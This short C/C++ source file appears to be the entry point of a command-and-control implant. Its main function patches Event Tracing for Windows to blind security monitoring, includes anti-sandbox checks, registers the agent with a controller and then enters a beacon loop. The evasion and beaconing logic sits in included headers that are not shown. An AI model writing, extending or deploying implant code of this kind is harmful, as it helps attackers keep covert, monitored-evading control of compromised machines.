#include "core/agent.h"
#include "core/AgentConfig.h"
#include "Utils/etw_patching.h"
#include "anti-sandbox/antisandbox.h"
int main() {
 
    etwpatching();
    AgentConfig cfg  = GetAgentConfig();
    TargetInfo  info = {};

    MyString id = RegisterAgent(info, cfg);
    if (id.empty()) return 1;

    BeaconLoop(cfg);
    return 0;
}